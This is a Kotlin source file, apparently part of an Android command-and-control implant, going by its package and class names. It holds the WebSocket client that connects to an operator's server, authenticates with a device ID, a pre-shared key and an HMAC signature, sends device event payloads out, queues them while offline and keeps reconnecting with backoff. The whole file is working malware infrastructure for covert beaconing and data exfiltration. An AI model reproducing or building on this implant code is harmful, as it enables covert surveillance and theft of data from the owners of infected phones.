package com.c2.implant.net

import android.content.Context
import android.util.Base64
import com.c2.implant.core.CryptoLayer
import com.c2.implant.core.DeviceAuth
import com.c2.implant.core.ImplantConfig
import com.c2.implant.core.J
import com.c2.implant.core.RouteDeriver
import kotlinx.serialization.json.JsonObject
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import okio.ByteString.Companion.toByteString
import java.security.MessageDigest
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

class WsClient private constructor(
    private val ctx: Context,
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
) {
    private val http = OkHttpClient.Builder()
        .pingInterval(30, TimeUnit.SECONDS)
        .build()

    private val outbound = ConcurrentLinkedQueue<ByteArray>()
    private val maxQueue = 100
    private val connected = AtomicBoolean(false)
    private val counter = AtomicLong(System.currentTimeMillis())
    private var ws: WebSocket? = null
    private var backoffMs = 1000L
    private val running = AtomicBoolean(true)

    fun start() {
        running.set(true)
        connect()
    }

    fun stop() {
        running.set(false)
        try { ws?.close(1000, "bye") } catch (_: Throwable) {}
        ws = null
    }

    private fun wsUrl(): String {
        var base = cfg.serverUrl
        base = when {
            base.startsWith("https://") -> "wss://" + base.removePrefix("https://")
            base.startsWith("http://")  -> "ws://"  + base.removePrefix("http://")
            else -> "ws://$base"
        }
        base = base.trimEnd('/')
        return "$base/ws"
    }

    // Server's _ws_connect reads auth["device_id"], auth["psk"],
    // auth["timestamp"], auth["counter"], auth["signature"].
    // The signature is computed the same way as sign_request() in crypto_layer.py:
    //   canonical = "WS\n/ws\n<ts>\n<counter>\n<sha256(b'').hexdigest()>"
    //   key       = HKDF(psk, salt=device_id, info="c2-device-auth-v4")
    //   sig       = HMAC-SHA256(key, canonical) -> hex
    private fun authPayload(): String {
        val deviceId = cfg.deviceId
        val ts = (System.currentTimeMillis() / 1000L).toString()
        val c = counter.incrementAndGet().toString()
        val bodyHash = MessageDigest.getInstance("SHA-256")
            .digest(ByteArray(0))
            .joinToString("") { "%02x".format(it) }
        val canonical = "WS\n/ws\n$ts\n$c\n$bodyHash".toByteArray()
        val key = DeviceAuth.authKey(cfg.psk, deviceId)
        val sig = CryptoLayer.hmac(key, canonical)
        val sigHex = sig.joinToString("") { "%02x".format(it) }

        val auth = J.obj()
            .put("device_id", deviceId)
            .put("psk", cfg.psk)
            .put("timestamp", ts)
            .put("counter", c)
            .put("signature", sigHex)
            .putArray("protocol_versions", listOf(
                kotlinx.serialization.json.JsonPrimitive(3),
                kotlinx.serialization.json.JsonPrimitive(4)))
            .build()
        return auth.toString()
    }

    private fun connect() {
        if (!running.get()) return
        val req = Request.Builder().url(wsUrl()).build()
        val listener = object : WebSocketListener() {
            override fun onOpen(webSocket: WebSocket, response: Response) {
                connected.set(true)
                backoffMs = 1000L
                try { webSocket.send(authPayload()) } catch (_: Throwable) {}
                flushQueue(webSocket)
            }

            override fun onMessage(webSocket: WebSocket, text: String) {}
            override fun onMessage(webSocket: WebSocket, bytes: okio.ByteString) {}

            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                connected.set(false)
                scheduleReconnect()
            }

            override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                connected.set(false)
                scheduleReconnect()
            }
        }
        try { ws = http.newWebSocket(req, listener) }
        catch (_: Throwable) { scheduleReconnect() }
    }

    private fun scheduleReconnect() {
        if (!running.get()) return
        val delay = backoffMs
        backoffMs = (backoffMs * 2).coerceAtMost(60000L)
        Thread {
            try { Thread.sleep(delay) } catch (_: Throwable) {}
            connect()
        }.apply { isDaemon = true }.start()
    }

    private fun flushQueue(webSocket: WebSocket) {
        while (true) {
            val b = outbound.poll() ?: break
            try { webSocket.send(b.toByteString()) } catch (_: Throwable) {}
        }
    }

    fun send(event: String, payload: JsonObject) {
        val o = J.obj()
            .put("event", event)
            .put("payload", payload)
            .put("device_id", cfg.deviceId)
            .build()
        val bytes = o.toString().toByteArray(Charsets.UTF_8)
        val w = ws
        if (w != null && connected.get()) {
            try { w.send(bytes.toByteString()); return } catch (_: Throwable) {}
        }
        if (outbound.size >= maxQueue) outbound.poll()
        outbound.add(bytes)
    }

    companion object {
        @Volatile private var instance: WsClient? = null
        fun init(ctx: Context, cfg: ImplantConfig, routes: RouteDeriver): WsClient {
            val c = instance ?: WsClient(ctx.applicationContext, cfg, routes)
                .also { instance = it }
            c.start()
            return c
        }
        fun get(): WsClient? = instance
    }
}
